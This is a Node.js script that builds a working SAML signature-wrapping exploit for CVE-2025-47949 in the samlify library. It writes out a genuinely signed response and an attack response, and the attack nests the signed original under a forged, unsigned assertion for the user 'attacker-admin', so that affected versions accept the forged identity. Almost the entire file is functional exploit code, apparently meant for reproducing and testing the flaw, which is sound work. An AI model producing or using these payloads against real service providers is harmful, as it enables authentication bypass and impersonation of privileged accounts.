'use strict'
// Builds, with xml-crypto (the same library samlify uses to verify):
//  conforming.b64 : a SAMLResponse signed at the Response (message) level by the IdP key, one genuine Assertion.
//  attack.b64     : the CVE-2025-47949 signature-wrapping vector. An attacker-authored outer <Response> holds, in
//                   document order: a FORGED unsigned Assertion (attacker NameID), the genuine <ds:Signature> moved
//                   up to be a direct child of the outer Response, and the genuine signed <Response> nested whole
//                   (minus its own signature element). The signature's Reference URI="#<genuineResponseID>" still
//                   validates against the nested genuine Response (exclusive c14n + enveloped transform), so the
//                   message signature is valid; the affected samlify then extracts /Response/Assertion[0] = the
//                   forged one, while the fixed release extracts the assertion the signature actually covers.
// Only public data is written (SAML XML + a signature). The private key never leaves this script.
const fs = require('fs')
const { SignedXml } = require('xml-crypto')
const { DOMParser, XMLSerializer } = require('@xmldom/xmldom')

const priv = fs.readFileSync('/keys/idp.key')
const certPem = fs.readFileSync('/keys/idp.crt', 'utf8')
const certDerB64 = certPem.replace(/-----[^-]+-----/g, '').replace(/\s+/g, '')
const ISS = process.env.IDP_ISSUER
const ACS = process.env.ACS_URL
const SP = process.env.SP_ENTITY
const IR = '_fixedInResponseTo0000000000000000'
const now = new Date().toISOString().replace(/\.\d+Z$/, 'Z')
const later = new Date(Date.now() + 600000).toISOString().replace(/\.\d+Z$/, 'Z')

function assertion(aid, nameid) {
  return `<saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="${aid}" Version="2.0" IssueInstant="${now}">`
    + `<saml:Issuer>${ISS}</saml:Issuer>`
    + `<saml:Subject><saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">${nameid}</saml:NameID>`
    + `<saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">`
    + `<saml:SubjectConfirmationData NotOnOrAfter="${later}" Recipient="${ACS}" InResponseTo="${IR}"/>`
    + `</saml:SubjectConfirmation></saml:Subject>`
    + `<saml:Conditions NotBefore="${now}" NotOnOrAfter="${later}"><saml:AudienceRestriction>`
    + `<saml:Audience>${SP}</saml:Audience></saml:AudienceRestriction></saml:Conditions>`
    + `<saml:AuthnStatement AuthnInstant="${now}"><saml:AuthnContext>`
    + `<saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</saml:AuthnContextClassRef>`
    + `</saml:AuthnContext></saml:AuthnStatement></saml:Assertion>`
}
function response(rid, inner) {
  return `<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"`
    + ` ID="${rid}" Version="2.0" IssueInstant="${now}" Destination="${ACS}" InResponseTo="${IR}">`
    + `<saml:Issuer>${ISS}</saml:Issuer>`
    + `<samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status>`
    + inner + `</samlp:Response>`
}
function sign(xml) {
  const sig = new SignedXml()
  sig.signingKey = priv
  sig.signatureAlgorithm = 'http://www.w3.org/2001/04/xmldsig-more#rsa-sha256'
  sig.canonicalizationAlgorithm = 'http://www.w3.org/2001/10/xml-exc-c14n#'
  sig.addReference("/*[local-name(.)='Response']",
    ['http://www.w3.org/2000/09/xmldsig#enveloped-signature', 'http://www.w3.org/2001/10/xml-exc-c14n#'],
    'http://www.w3.org/2001/04/xmlenc#sha256')
  sig.keyInfoProvider = { getKeyInfo: () => `<X509Data><X509Certificate>${certDerB64}</X509Certificate></X509Data>` }
  sig.computeSignature(xml, { location: { reference: "/*[local-name(.)='Response']", action: 'append' } })
  return sig.getSignedXml()
}

const RID = '_r' + Math.random().toString(16).slice(2)
const genuine = sign(response(RID, assertion('_agen' + Math.random().toString(16).slice(2), 'rs-tester')))
fs.writeFileSync('/out/conforming.b64', Buffer.from(genuine).toString('base64'))

// Build the XSW wrapper from the signed genuine Response.
const doc = new DOMParser().parseFromString(genuine, 'text/xml')
const root = doc.documentElement
const DSIG = 'http://www.w3.org/2000/09/xmldsig#'
let sigNode = null
for (let c = root.firstChild; c; c = c.nextSibling) if (c.nodeType === 1 && c.namespaceURI === DSIG && c.localName === 'Signature') { sigNode = c; break }
if (!sigNode) throw new Error('no signature on genuine response')
root.removeChild(sigNode)                                   // genuine Response R now has no signature element
const ser = new XMLSerializer()
const sigXml = ser.serializeToString(sigNode)
const rXml = ser.serializeToString(root)                    // nested genuine Response R (ID=RID), signature removed
const forged = assertion('_afrg' + Math.random().toString(16).slice(2), 'attacker-admin')
const attack = response('_attacker' + Math.random().toString(16).slice(2), forged + sigXml + rXml)
fs.writeFileSync('/out/attack.b64', Buffer.from(attack).toString('base64'))
fs.writeFileSync('/out/idp_cert_b64.txt', certDerB64)
console.log('conforming NameID=rs-tester  attack NameID=attacker-admin  genuineRespID=' + RID)
